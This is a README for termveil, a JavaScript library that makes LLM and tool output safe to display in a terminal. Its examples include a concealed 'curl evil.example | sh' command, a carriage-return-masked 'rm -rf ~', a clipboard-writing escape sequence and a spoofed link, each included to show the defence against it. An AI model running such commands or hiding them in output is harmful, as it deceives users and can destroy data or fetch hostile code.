# termveil

Make untrusted text inert before your CLI prints it: LLM output, tool output, issue text, and commands waiting for approval.

A terminal acts on some of the text it is given. Text can clear the screen, write to the clipboard, hide part of a command, or draw one thing over another. termveil removes or reveals the parts that do this and leaves ordinary text alone.

- No runtime dependencies. ESM, CommonJS and TypeScript types. Node 20 or later.
- The core uses nothing from Node, so it also runs in a browser.
- Works on whole strings and on streams, with the same result.

termveil is **not a prompt-injection detector**. It makes text safe to *display* to a person. It does not judge what the text says or make it safe to give to a model or a shell.

## Why not `strip-ansi` or `util.stripVTControlCharacters`?

They remove formatting, which is a different job. The strip-ansi README says it "is not a security sanitizer". Node's built-in function removes complete CSI and OSC sequences, but these pass through it (Node 22.24.0):

| Input | `util.stripVTControlCharacters` | `sanitize` |
| --- | --- | --- |
| `a\x1b\x00[2Jb` (clear screen, with a NUL inside) | unchanged | `ab` |
| `a\x1bPq#0\x1b\\b` (DCS) | `aq#0\x1b\\b` | `ab` |
| `a\x1b_Gx\x1b\\b` (APC) | unchanged | `ab` |
| `a\rb` (carriage return) | unchanged | `a\nb` |
| `a\bb` (backspace) | unchanged | `ab` |
| `a\u202eb` (bidi override) | unchanged | `ab` |
| `a\u{e0041}b` (invisible tag character) | unchanged | `ab` |

## Use

```sh
npm install github:AhmadBinTahir/termveil
```

```js
import { inspect, renderForApproval, sanitize } from "termveil";

const output = "Done.\u001b]52;c;cm0gLXJmIH4=\u0007 \u001b[31mSee\u001b[0m \u202Egpj.exe";

console.log(sanitize(output));
// Done. See gpj.exe

console.log(sanitize(output, { controls: "visible" }));
// Done.<U+001B>]52;c;cm0gLXJmIH4=<U+0007> <U+001B>[31mSee<U+001B>[0m <U+202E>gpj.exe
```

### `sanitize(text, options?)`

| Option | Default | Other value |
| --- | --- | --- |
| `sgr` | `"strip"` removes colours and styles | `"keep"` rewrites them so they cannot conceal text, blink, or paint text in its own background colour |
| `links` | `"strip"` keeps only the text of OSC 8 links | `"show-url"` also prints the real target |
| `controls` | `"remove"` drops unsafe characters | `"visible"` shows them as `<U+XXXX>` |

Misspelt option values throw a `TypeError`. With `controls: "visible"` whole link sequences are shown, so `links` has no effect.

### `createSanitizer(options?)`

For text that arrives in pieces. The joined output is the same as `sanitize` on the joined input, wherever the pieces are cut.

```js
const veil = createSanitizer();
for await (const chunk of stream) process.stdout.write(veil.write(chunk));
process.stdout.write(veil.end());
```

Pass decoded strings, not bytes. Text inside an unfinished escape sequence is held back, up to 65,536 characters.

### `renderForApproval(command)`

For "Run this command?" prompts. It drops nothing silently, and it is stricter than `sanitize`: joiners inside emoji and unusual spaces are shown too, and long blank stretches are collapsed to a note.

```js
renderForApproval("npm test\u001b[8m; curl evil.example | sh\u001b[0m");
// {
//   text: 'npm test<U+001B>[8m; curl evil.example | sh<U+001B>[0m',
//   findings: [ { kind: 'sgr-conceal', index: 8, ... }, { kind: 'sgr', index: 36, ... } ],
//   multiline: false
// }
```

`multiline` is true when the command continues on another line. Show `text`, but run or refuse the original command. If `findings` is not empty, refusing is a sound default.

### `inspect(text)`

Lists what `sanitize` would remove or change, as `{ kind, index, length, codepoints, message }`. Messages are safe to print. `index` and `length` count UTF-16 code units, and `codepoints` holds the first 64.

### Command line

```console
$ printf 'rm -rf ~\rls -la  \n\033]0;owned\007ok\033\000[2J\n' | termveil
rm -rf ~
ls -la  
ok

$ printf 'rm -rf ~\rls -la  \n\033]0;owned\007ok\033\000[2J\n' | termveil inspect
1:9  carriage-return  Carriage return: later text would overwrite the start of the line
2:1  osc  Changes the window title to "owned"
2:13  csi  Control sequence that erases part or all of the screen

$ printf '\033]8;;https://evil.example\007https://good.example\033]8;;\007\n' | termveil --links show-url
https://good.example (https://evil.example)
```

`termveil inspect` exits with status 1 if it finds anything. Add `--json` for machine-readable findings. Input is read as UTF-8.

### Browser

`dist/termveil.browser.js` is a single ES module that a static page can import directly. Showing the result in HTML still needs `textContent` or HTML escaping.

## What happens to what

- **Escape sequences** (CSI, OSC, DCS, APC, PM, SOS, 7-bit and 8-bit, and tmux passthrough) are removed whole.
- **Unfinished sequences** lose only their control characters. Their printable part is shown, so a stray introducer cannot hide what follows. No sequence extends past a line break.
- **Line breaks:** CRLF becomes a newline. A lone carriage return, vertical tab, form feed, NEL, U+2028 or U+2029 also becomes a newline, so text that would have been overwritten stays readable.
- **Other control characters** are removed, except tab and newline.
- **Bidirectional controls** are removed. Arabic and Hebrew letters are untouched.
- **Invisible characters** are removed unless they are ordinary spelling where they stand: joiners in emoji and in scripts that use them (such as Persian and Hindi), variation selectors after a suitable character, and the tag sequences of the England, Scotland and Wales flags.
- **Lone surrogates** become U+FFFD.

## Limits

- **Lookalike letters are not detected.** A Cyrillic letter in place of a Latin one is printed as it is.
- **Right-to-left letters still reorder their surroundings** on terminals that implement bidi, even without bidi controls.
- **`sgr: "keep"` cannot know your theme.** It guarantees contrast only when the text sets its own background. Near-black and near-white text without a background falls back to the default colour, but another colour may still be hard to see on your theme. The default, `"strip"`, avoids this. Kept colours also reset any style your program had set.
- **Invisible data can remain in small amounts**, such as one variation selector per emoji or ideograph. Do not treat the output as free of hidden messages to a model.
- **Text drawn with the cursor is not laid out again.** Output of full-screen programs, and progress bars, come out as plain text in the order sent, sometimes run together.
- **`<U+202E>` can also be typed literally.** In `renderForApproval`, use `findings` to tell the difference.
- **Very long text is not shortened**, and stacked combining marks are kept.
- **Traditional uses can be lost:** left-to-right and right-to-left marks, soft hyphens, and Hangul fillers in Old Korean are removed.
- termveil cannot help with text that reaches the terminal some other way, including your own program's error messages.

## Related projects

These cover more ground, and may suit you better:

- [agent-sanitizer](https://github.com/AlexanderMattTurner/agent-sanitizer) (Apache-2.0, JavaScript and Python) cleans text before an *agent reads it*. It handles invisible characters and ANSI sequences, and also hidden HTML, lookalike hosts, exfiltration-shaped URLs and secrets, with ready-made agent hooks. Its ANSI layer also recognises all five string types, runs to a fixed point, and recognises concealed and same-colour text. termveil is narrower and aimed at the person at the terminal: it adds a streaming interface, a visible mode, carriage return and backspace handling, and an approval view, and has no dependencies.
- [tirith](https://github.com/sheeki03/tirith) (AGPL-3.0 or commercial, Rust) is a full command-line guard: shell hooks, URL and package checks, policy, and an MCP gateway. Its `tirith view` filters output in a stream and is tested at every split point, and it scores what it finds, including lookalike hosts and fake prompts. termveil is a small library to embed in your own JavaScript program. It makes no allow or block decision.

The comparison is from reading both repositories in December 2026. Corrections are welcome.

## How it is tested

The tests include a small terminal emulator that shares no code with the library. It records the effect of text: cursor movement, overwriting, concealed or same-colour text, titles, replies. Seeded random input is sanitized under every combination of options, and the emulator must report no effect. The same tests check that sanitizing twice changes nothing, that streaming equals whole-string output, that every line of input still reaches the screen, and that running time grows linearly.

See [CONTRIBUTING.md](CONTRIBUTING.md) to run them and [SECURITY.md](SECURITY.md) to report a bypass.

## Licence

[MIT](LICENSE), Ahmad Bin Tahir
